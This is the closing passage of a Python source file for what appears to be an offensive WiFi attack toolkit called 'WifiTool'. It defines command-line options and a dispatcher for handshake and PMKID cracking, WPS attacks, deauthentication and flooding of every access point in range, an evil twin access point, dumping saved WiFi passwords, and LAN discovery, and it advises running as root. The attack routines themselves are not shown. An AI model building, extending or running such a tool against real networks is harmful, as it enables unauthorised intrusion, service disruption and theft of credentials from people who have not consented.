    p.add_argument("--ddos", nargs="?", const="", metavar="IFACE", help="flood every AP in range")
    p.add_argument("--fake", action="store_true", help="start evil twin AP")
    p.add_argument("--steal", action="store_true", help="dump saved WiFi passwords")
    p.add_argument("--cracker", metavar="FILE", help="crack an existing capture file")
    p.add_argument("--ip", nargs="?", const="", metavar="TARGET", help="IP geolocation + LAN discovery")
    p.add_argument("--list-ifaces", action="store_true", help="list wireless interfaces")
    p.add_argument("--wordlist", default="/usr/share/worldist/rockyou.txt".replace("worldist", "wordlists"))
    p.add_argument("--bssid")
    p.add_argument("--channel")
    p.add_argument("--ssid")
    p.add_argument("--psk")
    p.add_argument("--uplink")
    p.add_argument("--iface")
    p.add_argument("--seconds", type=int, default=14)
    p.add_argument("--no-color", action="store_true")
    p.add_argument("-v", "--version", action="version", version=f"WifiTool {VERSION}")
    return p


def cli(args):
    if args.no_color:
        _C.enabled = False
    if args.list_ifaces:
        for i in list_ifaces():
            print(i)
        return

    if args.scan is not None:
        scan_only(args.scan or args.iface, args.seconds)
    elif args.crack is not None:
        crack_wifi(args.crack or args.iface, args.bssid, args.wordlist, args.seconds, args.channel)
    elif args.pmkid is not None:
        pmkid_attack(args.pmkid or args.iface, args.bssid, args.wordlist, max(args.seconds, 30), args.channel)
    elif args.wps is not None:
        wps_attack(args.wps or args.iface, args.bssid, args.channel)
    elif args.dos is not None:
        dos_wifi(args.dos or args.iface, args.bssid, args.channel)
    elif args.ddos is not None:
        ddos_wifi(args.ddos or args.iface, max(args.seconds, 30))
    elif args.fake:
        fake_wifi(args.iface, args.uplink, args.ssid, args.bssid, args.channel, args.psk)
    elif args.steal:
        steal_wifi()
    elif args.cracker:
        password_cracker(args.cracker, args.wordlist, args.bssid)
    elif args.ip is not None:
        ip_seeker(args.ip)
    else:
        interactive()


def main():
    args = build_parser().parse_args()
    try:
        cli(args)
    finally:
        cleanup()


if __name__ == "__main__":
    if os.name != "nt" and os.geteuid() != 0:
        print(f"{C.YELLOW}[!] Tip: run as root for full functionality.{C.RESET}\n")
    main()